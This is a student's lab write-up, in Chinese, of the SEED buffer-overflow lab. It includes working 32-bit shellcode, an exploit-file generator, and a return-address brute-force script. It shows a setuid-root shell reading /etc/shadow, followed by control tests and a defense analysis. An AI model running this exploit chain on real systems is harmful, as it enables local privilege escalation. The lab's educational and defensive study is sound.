# 让栈上的返回地址拐个弯：缓冲区溢出实验

**课程：**《Linux内核原理与分析》（BESTI-CS-2026-2027-1-LKPA）　**实验：** 第十二周预习作业（缓冲区溢出漏洞实验）　**姓名：** 叶丁再　**学号：** 20262809　**日期：** 2026 年 12 月 3 日

---

## 一、这次要回答什么

这次换了一个方向：前十一周都在读内核怎么把系统调用、进程、调度做对，这次站到反面——一个写 C 的人少写了一个长度检查，别人就能拿走 root。

蓝桥云课的《缓冲区溢出漏洞实验》给的程序只有二十几行，缓冲区 12 字节，读进来的文件 517 字节。问题很具体：

1. 12 字节的缓冲区，凭什么能改掉函数返回地址？
2. 改掉之后往哪跳？跳过去的地址是怎么算出来的？
3. 算出来的地址为什么经常不管用？系统里到底有哪几道锁在拦这件事？

这三个问题分别对应实验里的三块：反汇编找偏移、gdb 读地址、以及"练习"里让改 ASLR 和改 `/bin/sh` 的两组对照。

## 二、实验环境与准备

环境是蓝桥云课的远程 Ubuntu，内核 4.4，gcc 5.4：

```text
Linux iZbp1ab31co4fbrcx6wma4Z 4.0.4-210-generic #242-Ubuntu SMP ... x86_64 GNU/Linux
gcc (Ubuntu 5.4.0-6ubuntu1~16.04.12) 5.4.0 20160609
NAME="Ubuntu"  VERSION="16.04.7 LTS (Xenial Xerus)"
```

![实验环境：Ubuntu 16.04.7、内核 4.4.0-210、gcc 5.4.0](图片/01-实验环境版本.png)

线上机是 64 位，而要看懂栈帧得用 32 位，所以先装 32 位工具链：

```bash
sudo apt-get update
sudo apt-get install -y lib32z1 libc6-dev-i386 lib32readline6-dev gdb
```

装完先做两件事，这两件事决定了后面所有结论能不能成立。

第一，关掉地址空间随机化。开了它，栈的起始地址每次都不一样，"猜地址"就无从谈起：

```bash
sudo sysctl -w kernel.randomize_va_space=0
# kernel.randomize_va_space = 0
```

第二，把 `/bin/sh` 指向 zsh。原因稍微绕：Ubuntu 的 `/bin/sh` 是 dash 的软链接，而 bash、dash 这类 shell 在发现自己是被 setuid 程序拉起来的时候，会主动把有效用户 ID 降回真实用户 ID。这样一来，就算 shellcode 跑起来了，`execve("/bin/sh")` 得到的也是一个普通用户 shell，看不出攻击成功。zsh 不做这个降权，所以课程让我们临时把 `/bin/sh` 换成 zsh，重现"没有这道防护的年代"。

```bash
sudo sh -c 'cd /bin; rm -f sh; ln -s zsh sh'
ls -l /bin/sh
# lrwxrwxrwx 1 root root 3 /bin/sh -> zsh
```

![关掉 ASLR、把 /bin/sh 指向 zsh](图片/02-关闭ASLR并把sh指向zsh.png)

## 三、12 字节的缓冲区，为什么能改掉返回地址

漏洞程序就是课程给的那份 `stack.c`：`bof()` 里 `char buffer[12]`，然后 `strcpy(buffer, str)`；`main()` 从一个叫 `badfile` 的文件里读 517 字节，交给 `bof()`。

```c
int bof(char *str)
{
    char buffer[12];
    strcpy(buffer, str);   /* 没有长度检查，这一点就是全部问题 */
    return 1;
}

int main(int argc, char **argv)
{
    char str[517];
    FILE *badfile;
    badfile = fopen("badfile", "r");
    fread(str, sizeof(char), 517, badfile);
    bof(str);
    printf("Returned Properly\n");
    return 1;
}
```

`strcpy` 不知道 `buffer` 只有 12 字节，来多少抄多少，一路往高地址方向铺过去。栈上紧挨着 `buffer` 的两样东西是：保存的 EBP，再往上是函数的返回地址。铺够长度，返回地址就被覆盖成我们给的值。

到底要铺多少？不能靠数，要看编译器怎么摆。编译时三个参数把三道防护拆掉：

```bash
gcc -m32 -g -z execstack -fno-stack-protector -o stack stack.c
chmod u+s stack          # 让它成为 setuid root，攻击成功才有意义
```

`-fno-stack-protector` 关掉栈保护（canary），`-z execstack` 让栈可执行（否则 shellcode 会被 NX 拦下），`-m32` 用 32 位。

![编译出 setuid root 的 stack（-rwsr-xr-x 1 root root）](图片/03-编译出setuid的stack.png)

然后用反汇编确认布局：

```text
080484bb <bof>:
 80484bb: 55                  push   ebp
 80484bc: 89 e5               mov    ebp,esp
 80484be: 83 ec 18            sub    esp,0x18
 80484c1: 83 ec 08            sub    esp,0x8
 80484c4: ff 75 08            push   DWORD PTR [ebp+0x8]     ; str
 80484c7: 8d 45 ec            lea    eax,[ebp-0x14]          ; &buffer
 80484ca: 50                  push   eax
 80484cb: e8 a0 fe ff ff      call   8048370 <strcpy@plt>
 80484d8: c9                  leave
 80484d9: c3                  ret
```

`lea eax,[ebp-0x14]` 这句就是答案：`buffer` 的起点是 `ebp-0x14`（20 字节，比声明的 12 字节多，是编译器为对齐留的空隙），返回地址在 `ebp+4`。两者相差 `0x18`，也就是 24 字节。

![bof 的反汇编：缓冲区在 ebp-0x14、返回地址在 ebp+4](图片/04-bof反汇编与缓冲区偏移.png)

再用 gdb 把地址读出来对一遍：

```text
(gdb) break bof
(gdb) run
Breakpoint 1, bof (str=0xffffdd7d "") at stack.c:14
$1 = (char (*)[12]) 0xfffffda4          # &buffer
$2 = (void *) 0xfffffdb8                # $ebp
```

`0xfffffdb8 - 0xfffffda4 = 0x14`，和反汇编对得上。

![gdb 里读到 buffer 与 ebp，两者相差 0x14](图片/05-gdb读buffer地址与ebp.png)

## 四、写攻击程序：雪橇、shellcode、一个地址

`badfile` 里放什么，自己写程序生成。结构就三段：

- 前面一大片 `0x90`（NOP），叫"雪橇"：只要跳进来的位置落在雪橇里，CPU 会一路滑到 shellcode，落点偏几十字节也不影响；
- 中间一段 shellcode，作用是 `execve("/bin/sh", ["/bin/sh", NULL], NULL)`；
- 返回地址那一格填 shellcode 附近的地址。

```c
char shellcode[] =
    "\x31\xc0"              /* xorl %eax,%eax     */
    "\x50"                  /* pushl %eax         */
    "\x68""//sh"            /* pushl $0x68732f2f  */
    "\x68""/bin"            /* pushl $0x6e69622f  */
    "\x89\xe3"              /* movl %esp,%ebx     */
    "\x50"                  /* pushl %eax         */
    "\x53"                  /* pushl %ebx         */
    "\x89\xe1"              /* movl %esp,%ecx     */
    "\x99"                  /* cdq                */
    "\xb0\x0b"              /* movb $0xb,%al      */
    "\xcd\x80";             /* int $0x80          */

#define RET_OFFSET 24       /* 上面量出来的：buffer 到返回地址 24 字节 */
#define SC_OFFSET  100      /* shellcode 放在雪橇中间 */

int main(int argc, char **argv)
{
    char buffer[517];
    unsigned int ret = (unsigned int) strtoul(argv[1], NULL, 16);

    memset(buffer, 0x90, 517);
    memcpy(buffer + SC_OFFSET, shellcode, sizeof(shellcode) - 1);
    memcpy(buffer + RET_OFFSET, &ret, 4);

    FILE *badfile = fopen("badfile", "w");
    fwrite(buffer, 517, 1, badfile);
    fclose(badfile);
    return 0;
}
```

课程给的示例是把地址硬编码在 `strcpy(buffer, "...\x??\x??\x??\x??...")` 里，我把地址做成了命令行参数：换一个候选地址只要改一个参数，不用改代码重编译，后面扫地址的时候差别很大。

## 五、地址从哪来：gdb 给的地址不一定是运行时的地址

按 gdb 读到的 `&buffer = 0xfffffda4`，shellcode 在 `buffer+100`，返回地址填 `0xfffffe08`：

```text
$ ./exploit 0xfffffe08
badfile written: ret=0xfffffe08 sc_off=100 ret_off=24
$ ./stack
[1] 4038 segmentation fault  ./stack
```

一次没中。原因不神秘：gdb 自己带着一堆环境变量和它自己的栈帧，程序在 gdb 里跑和直接跑，栈顶差着几百字节，`&buffer` 自然不是一个数。

于是换一个笨办法：在**同一个 shell 环境里**把候选地址一个个试。脚本用 `./exploit` 写 `badfile`、跑 `./stack`，用 `id` 的输出判断有没有跳进 shellcode：

```bash
for lo in 0xfffff000 0xffffe000 0xffffd000; do
  for i in $(seq 0 4 4092); do
    a=$(printf '0x%08x' $((lo + i)))
    ./exploit "$a" >/dev/null 2>&1
    out=$(echo id | ./stack 2>/dev/null)
    case "$out" in *uid=*) echo "HIT $a"; echo "$out"; exit 0;; esac
  done
done
```

扫到 `0xfffffd8c` 命中：

```text
HIT 0xfffffd8c
uid=1000(shiyanlou) gid=1000(shiyanlou) euid=0(root) groups=1000(shiyanlou),27(sudo),999(docker)
```

![扫到 0xfffffd8c：id 里出现 euid=0](图片/06-扫到返回地址并拿到root.png)

注意 `uid=1000` 而 `euid=0`：真实用户还是 shiyanlou，有效用户是 root——这正是 setuid 程序的语义，也正是攻击者要的东西。

拿到地址后就不必再扫了：`./exploit 0xfffffd8c` 写好 `badfile`，再 `./stack`，直接掉进一个 root shell：

```text
$ ./exploit 0xfffffd8c >/dev/null
$ ./stack
# id
uid=1000(shiyanlou) gid=1000(shiyanlou) euid=0(root) groups=...
# whoami
root
# head -1 /etc/shadow | cut -c1-20
root:$6$w3lCU2ynSMG
# ls -l /tmp/stack
-rwsr-xr-x 1 root root 9752 Dec  3 14:27 /tmp/stack
```

![root 权限的证据：whoami、/etc/shadow、setuid 位](图片/07-root权限证据.png)

`/etc/shadow` 只有 root 能读，能读出来说明拿到的是真的 root 权限，不是"看起来像"。

## 六、三组对照：到底是哪道锁在起作用

课程"练习"要求改两个条件再试一遍。这三组对照，比成功本身更说明问题。

**第一组：ASLR 开着（`randomize_va_space=2`）**

```text
$ sudo sysctl -w kernel.randomize_va_space=2
kernel.randomize_va_space = 2
$ ./exploit 0xfffffd8c >/dev/null; ./stack
[1] 14632 segmentation fault  ./stack
$ ./exploit 0xfffffd8c >/dev/null; ./stack
[1] 14638 segmentation fault  ./stack
```

同一个 `badfile`，两次都崩。栈的起始地址每次进程启动都换，写死的返回地址落空，跳到不存在的页上，段错误。这就是 ASLR 的作用：**它不阻止溢出，它让"猜地址"变成掷骰子**。

![打开 ASLR 后，同一个地址两次都段错误](图片/08-打开ASLR后攻击失败.png)

**第二组：`/bin/sh` 指向 bash**

```text
$ sudo sh -c 'cd /bin; rm -f sh; ln -s bash sh'
$ ls -l /bin/sh
lrwxrwxrwx 1 root root 4 /bin/sh -> bash
$ bash ~/Code/scan2.sh
HIT 0xfffffd8c
uid=1000(shiyanlou) gid=1000(shiyanlou) groups=1000(shiyanlou),27(sudo),999(docker)
```

这次 `HIT` 了——说明返回地址照样被改、shellcode 照样执行、`execve("/bin/sh")` 照样跑起来了；但 `id` 里没有 `euid=0`。bash 启动时发现自己的有效用户 ID 和真实用户 ID 不一致，主动降回真实用户。**攻击成功了，权限没拿到**：防线从"阻止执行"挪到了"执行了也不给你权限"。

![/bin/sh 指向 bash 时能跳进 shellcode，但拿不到 root](图片/09-sh指向bash后跳转成功但无root.png)

**第三组：`/bin/sh` 指向 zsh（实验步骤里的设置）**

同样的地址、同样的 `badfile`，拿到的是 `euid=0(root)`。差别只在 shell 肯不肯降权。这一步也让"为什么课程要你改 `/bin/sh`"变得具体：不改，实验现象就是"攻击成功但没有 root"，容易被误读成攻击失败。

三组放在一起看：

| 条件 | 返回地址被改 | shellcode 执行 | 拿到 root |
| --- | --- | --- | --- |
| ASLR=0，`/bin/sh`→zsh | 是 | 是 | **是** |
| ASLR=0，`/bin/sh`→bash | 是 | 是 | 否（bash 降权） |
| ASLR=2，`/bin/sh`→zsh | 否（地址落空） | 否（段错误） | 否 |

做完把环境还原：`ln -s dash /bin/sh`，`randomize_va_space` 改回 0，课程最后一节点"完成学习"。

![课程页面显示完成学习](图片/10-完成学习.png)

## 七、这套东西今天还灵不灵

实验里的三个编译参数，恰好对应今天编译器默认替你打开的三道锁：

| 防护 | 关掉它的开关 | 它拦的是什么 |
| --- | --- | --- |
| 栈保护（canary） | `-fno-stack-protector` | 在返回地址前放一个随机数，函数返回时校验，被改写就 abort |
| 不可执行栈（NX） | `-z execstack` | 栈上的字节不许当指令执行，shellcode 直接跑不起来 |
| 地址随机化（ASLR） | `sysctl kernel.randomize_va_space=0` | 每次运行栈/库地址都变，写死的返回地址失效 |
| 还有一个没关的 | 编译默认 | PIE：连代码段地址也随机，`0x080484bb` 这种固定地址不复存在 |

也就是说，2005 年 SEED 写这个实验的时候，关掉前两道、写死一个地址就能拿 root；今天默认编译出来的程序，这三道锁加 PIE 一起上，这套做法基本走不通。绕过它们的思路（ret2libc、ROP、信息泄露配合）就是把"跳到自己写的代码"换成"跳到已有代码的片段"，本质没变：**只要有一条路径能让数据变成控制流，防护就只是提高成本**。

顺带说一句和上一版第十二周作业（ZIP 暴力破解）的联系：那边也是"成本"问题——ZipCrypto 的 12 字节校验使单次尝试极便宜，于是 1 万次/秒、4 位 PIN 一秒破；这边 ASLR 让每次尝试的地址都不一样，成本从"算力"变成了"猜中概率"。两件事都在回答同一个问题：一次尝试多少钱。

## 八、收尾

这次实验动手的部分不多，但每一处都在纠正一个想当然：

- **偏移不能数，要量。** 声明 12 字节，实际占了 20 字节，返回地址在 24 字节处；不反汇编就会按 16 去填，然后对着段错误猜半天。
- **gdb 里的地址不是运行时的地址。** 差几百字节就足够让攻击失败，而这一点在文档里几乎不会写。可靠的做法是让"猜"发生在和真实运行一致的环境里。
- **攻击成功 ≠ 拿到权限。** 第二组对照里 shellcode 明明跑了，`id` 还是普通用户。不把这一步单独做一遍，很容易把"bash 降权"误判成"攻击失败"。
- **一道防护对应一种失败方式。** ASLR 让地址失效、NX 让代码失效、canary 让改写被发现、降权让权限拿不到；报错现象各不相同，反推回去就能知道是哪一层在起作用。

## 参考与版权说明

本实验来自 Syracuse University 的 SEED Labs（Copyright 2006–2014 Wenliang Du），蓝桥云课在此基础上做了适配，文档遵循 GNU Free Documentation License；课程文档见 <https://github.com/shiyanlou/seedlab>。

参考：

- 蓝桥云课《缓冲区溢出漏洞实验》：<https://www.lanqiao.cn/courses/231>
- SEED Labs 官方站点：<https://seedsecuritylabs.org/>
- 《Linux 内核分析》MOOC 课程：<http://mooc.study.163.com/course/USTC-100002900>

叶丁再（学号：20262809）。原创作品转载请注明出处：《Linux 内核分析》MOOC 课程：http://mooc.study.163.com/course/USTC-100002900
